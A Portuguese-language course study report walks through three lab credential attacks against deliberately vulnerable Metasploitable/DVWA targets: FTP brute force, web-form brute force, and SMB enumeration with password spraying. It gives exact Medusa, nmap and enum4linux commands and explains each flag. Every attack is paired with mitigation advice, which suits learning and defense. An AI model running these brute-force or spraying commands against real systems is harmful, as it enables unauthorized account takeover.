# Relatório de Estudo

## Sumário

- [Contexto](#contexto)
- [Ataque 1 — Brute force por FTP](#ataque-1--brute-force-por-ftp)
- [Ataque 2 — Brute force em formulário web (DVWA / HTTP POST)](#ataque-2--brute-force-em-formulário-web-dvwa--http-post)
- [Ataque 3 — Ataque em cadeia: enumeração SMB + password spraying](#ataque-3--ataque-em-cadeia-enumeração-smb--password-spraying)
- [Recomendações gerais de defesa](#recomendações-gerais-de-defesa)
- [Referência rápida de flags](#referência-rápida-de-flags)

---

## Contexto

Este relatório documenta um tópico concluído do curso de cibersegurança: a prática de
três ataques de **brute force de senhas** usando o **Kali Linux** contra uma máquina
vulnerável de propósito (Metasploitable / DVWA).

Brute force online significa tentar fazer login de verdade em um serviço de rede (FTP,
HTTP, SMB...), testando muitas combinações de usuário e senha até encontrar uma válida. É
um ataque **lento e barulhento** (gera muitos logs e pode disparar bloqueios), mas ainda
muito eficaz contra senhas fracas e serviços mal configurados.

A ferramenta principal usada foi o **Medusa**, apoiada por `nmap`, `enum4linux`,
`smbclient` e o cliente `ftp`. Para cada ataque abaixo há o objetivo, o passo a passo com
os comandos exatos, **notas explicativas de cada comando e flag**, e recomendações de
mitigação.

---

## Ataque 1 — Brute force por FTP

**Objetivo:** descobrir um par usuário/senha válido no serviço FTP (porta 21) e acessar o
servidor.

### Passo a passo

**1. Enumerar os serviços abertos no alvo**
```bash
nmap -sV -p 21,22,80,445,139 <IP_ALVO>
```

**2. Criar a lista de usuários**
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

**3. Criar a lista de senhas**
```bash
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```

**4. Rodar o Medusa contra o FTP**
```bash
medusa -h <IP_ALVO> -U users.txt -P pass.txt -M ftp -t 6
```

**5. Logar com o par que retornou `SUCCESS`**
```bash
ftp <IP_ALVO>
# informar o usuário e a senha encontrados
```

### Notas dos comandos e flags

| Comando / flag | O que faz |
|---|---|
| `nmap` | Scanner de rede: descobre portas abertas e serviços no alvo. |
| `-sV` | *Service/Version detection* — identifica qual serviço e qual versão rodam em cada porta (útil para achar versões vulneráveis). |
| `-p 21,22,80,445,139` | Limita o scan a essas portas: FTP (21), SSH (22), HTTP (80) e SMB/NetBIOS (445, 139). |
| `echo -e` | Imprime texto interpretando sequências de escape; `\n` vira quebra de linha, criando um item por linha. |
| `> arquivo.txt` | Redireciona a saída para um arquivo (cria/sobrescreve), montando a *wordlist*. |
| `medusa` | Ferramenta de brute force online modular e multiprotocolo. |
| `-h <IP_ALVO>` | *Host* único a ser atacado (use `-H arquivo` para vários hosts). |
| `-U users.txt` | Arquivo com a lista de **usuários** (`-u` seria um usuário único). |
| `-P pass.txt` | Arquivo com a lista de **senhas** / *wordlist* (`-p` seria uma senha única). |
| `-M ftp` | *Module* — seleciona o módulo/protocolo a atacar (aqui, FTP). |
| `-t 6` | 6 logins em paralelo **por host**. Valor baixo = mais discreto e menos risco de derrubar o serviço. |
| `ftp <IP_ALVO>` | Cliente FTP padrão, usado para validar manualmente a credencial obtida. |


### Mitigação — FTP

- **Abandonar FTP puro.** O FTP trafega **usuário e senha em texto claro**. Prefira
  **SFTP (sobre SSH)** ou **FTPS (FTP sobre TLS)**; se precisar de FTP, **force TLS**.
- **Senhas fortes e únicas**, e **remover contas padrão** (como `msfadmin`), que são as
  primeiras testadas.
- **Bloqueio por tentativas** com **fail2ban** (banir o IP após X falhas) ou lockout no
  servidor FTP.
- **Restringir acesso por rede** (firewall / allowlist de IPs); não expor o FTP à
  internet.
- **Monitorar e alertar** sobre rajadas de logins falhos.

---

## Ataque 2 — Brute force em formulário web (DVWA / HTTP POST)

**Objetivo:** adivinhar credenciais de um formulário de login web analisando a resposta
de falha da aplicação.

### Passo a passo

**1. Acessar a página de login do lab**
```
http://192.168.56.101/dvwa/login.php
```

**2. Inspecionar o formulário** — faça um login de teste e observe, no DevTools do
navegador (aba *Network*), os **nomes dos campos** enviados no POST (ex.: `username`,
`password`, `Login`) e a **mensagem de falha** exibida (ex.: *"Login failed"*).

**3. Criar as wordlists** de usuários (`users.txt`) e senhas (`pass.txt`), como no ataque 1.

**4. Rodar o Medusa contra o módulo HTTP (formulário POST)**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=login' \
  -m 'FAIL=Login failed' -t 6
```

### Notas dos comandos e flags

| Comando / flag | O que faz |
|---|---|
| `-M http` | Usa o módulo HTTP para atacar formulários web. |
| `-m PAGE:'/dvwa/login.php'` | Opção **específica do módulo** (`-m`): o **caminho** da página que recebe o POST. |
| `-m FORM:'username=^USER^&password=^PASS^&Login=login'` | O **corpo do POST**. `^USER^` e `^PASS^` são *placeholders* que o Medusa substitui por cada usuário/senha testados. `Login=login` é o campo do **botão** de envio (varia por aplicação — confira na inspeção). |
| `-m 'FAIL=Login failed'` | Texto que aparece **quando o login falha**. O Medusa considera sucesso toda resposta que **não** contém esse texto. Apontar a condição errada é o erro mais comum nesse módulo. |
| `-t 6` | 6 tentativas em paralelo (mesmo sentido do ataque 1). |

> **Dica:** sempre inspecione o formulário antes — o nome dos campos e o texto de
> falha/sucesso mudam de aplicação para aplicação. Se o Medusa "não entender" a resposta,
> o **Patator** (`http_fuzz` com filtros `-x`) costuma resolver filtrando por código HTTP,
> tamanho ou texto.

### Mitigação — login web

- **Rate limiting** (limitar tentativas por IP / por conta por minuto) e **account
  lockout** temporário após N falhas.
- **MFA (autenticação multifator)** — mesmo com a senha certa, o atacante não entra.
- **CAPTCHA** após algumas falhas, para frear a automação.
- **Mensagem de erro genérica.** Nunca diferencie "usuário não existe" de "senha
  incorreta": isso permite **enumerar usuários válidos**. Use sempre algo como
  *"Usuário ou senha inválidos"*.
- **Monitorar padrões** de muitas falhas vindas do mesmo IP ou contra muitas contas.
- **Senhas fortes**, bloqueio de senhas vazadas (ex.: checagem *Have I Been Pwned*) e
  HTTPS obrigatório (o DVWA em HTTP expõe tudo em texto claro).

---

## Ataque 3 — Ataque em cadeia: enumeração SMB + password spraying

**Cenário:** simulação de um ambiente corporativo mal configurado. Primeiro se
**enumeram** os usuários via SMB; depois se faz **password spraying** — poucas senhas
comuns testadas contra **muitos** usuários (o contrário do brute force clássico), para
evitar o bloqueio de contas.

### Passo a passo

**1. Enumerar o SMB do alvo, salvando a saída**
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

**2. Ler o relatório gerado**
```bash
less enum4_output.txt
```

**3. Criar a wordlist de usuários** a partir dos nomes identificados
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

**4. Criar a lista de senhas para o spraying**
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

**5. Rodar o Medusa contra o SMB**
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**6. Validar o acesso ao compartilhamento**
```bash
smbclient -L //192.168.56.101 -U msfadmin
# informar a senha obtida
```

### Notas dos comandos e flags

| Comando / flag | O que faz |
|---|---|
| `enum4linux` | Ferramenta de **enumeração** de sistemas Windows/Samba via SMB. |
| `-a` | *All* — roda todas as enumerações básicas (usuários, grupos, compartilhamentos, políticas de senha, etc.). |
| `\| tee enum4_output.txt` | O `tee` mostra a saída na tela **e** grava no arquivo ao mesmo tempo (o `\|` encadeia a saída do comando anterior). |
| `less enum4_output.txt` | Abre o arquivo para leitura paginada (navegação com setas, busca com `/`). |
| `-M smbnt` | Módulo do Medusa para autenticação **SMB/NTLM** (serviço de arquivos Windows). |
| `-t 2` | Apenas **2** logins paralelos por host — proposital no spraying, para **não disparar o bloqueio de conta**. |
| `-T 50` | Até **50 hosts em paralelo**. Aqui o alvo é só um, mas a flag permite espalhar o ataque por muitas máquinas de uma rede. |
| `smbclient -L //...` | Cliente SMB; `-L` **lista os compartilhamentos** disponíveis no alvo. |
| `-U msfadmin` | Define o **usuário** com que o `smbclient` se autentica (pedirá a senha). |

> **Por que spraying e não brute force?** No brute force você joga **muitas senhas contra
> um usuário** — o que rapidamente **bloqueia a conta**. No spraying você usa **poucas
> senhas (as mais comuns) contra muitos usuários**, ficando abaixo do limite de bloqueio
> de cada conta. Por isso o `-t` fica baixo e as senhas são poucas.

### Mitigação — SMB e password spraying

- **Desativar o SMBv1** (legado e inseguro) e manter o SMB atualizado; usar **assinatura
  SMB**.
- **Política de senhas forte** e **proibir senhas comuns** (`Welcome123`, `password`,
  nome da empresa + ano...), que são exatamente o alvo do spraying.
- **Bloqueio de conta** com limiar e janela bem calibrados — mas atenção: o spraying é
  desenhado para ficar **abaixo** desse limite, então ele sozinho não basta.
- **Detecção pelo padrão certo:** monitore **uma mesma senha falhando em muitas contas
  diferentes** num curto intervalo (assinatura clássica do spraying), não só "muitas
  falhas numa conta".
- **MFA** no acesso a recursos de rede.
- **Segmentação de rede** e restrição do SMB a quem realmente precisa; nunca expor SMB à
  internet.
- **Reduzir a enumeração anônima:** restringir *null sessions* e o acesso anônimo que o
  `enum4linux` explora para listar usuários.
- **Remover contas de serviço/padrão** desnecessárias e sem expiração.

---

## Recomendações gerais de defesa

Vale para qualquer serviço autenticado:

1. **Senhas fortes, longas e únicas** + bloqueio de senhas já vazadas.
2. **MFA em tudo que for crítico** — a defesa que mais reduz o impacto do brute force.
3. **Rate limiting + lockout** bem calibrados, no serviço e/ou com **fail2ban**.
4. **Criptografia em trânsito** (TLS/SSH): nada de FTP ou HTTP em texto claro.
5. **Remover contas padrão** e reduzir a superfície (fechar portas, segmentar a rede,
   não expor serviços à internet).
6. **Logs e monitoramento** com alertas para rajadas de falhas e para o padrão de
   spraying (uma senha × muitas contas).
7. **Mensagens de erro genéricas**, sem revelar se o usuário existe.

---

## Referência rápida de flags

| Flag (Medusa) | Significado |
|---|---|
| `-h` / `-H` | Host único / arquivo de hosts |
| `-u` / `-U` | Usuário único / arquivo de usuários |
| `-p` / `-P` | Senha única / arquivo de senhas (wordlist) |
| `-M <módulo>` | Protocolo/serviço a atacar (ftp, http, smbnt, ssh...) |
| `-m OPÇÃO:valor` | Opção específica do módulo (ex.: `PAGE`, `FORM`, `FAIL`) |
| `-t` | Logins paralelos **por host** |
| `-T` | **Hosts** em paralelo |
| `-f` / `-F` | Para no 1º sucesso no host / em qualquer host |
| `-n` / `-O` | Porta customizada / salvar log em arquivo |

---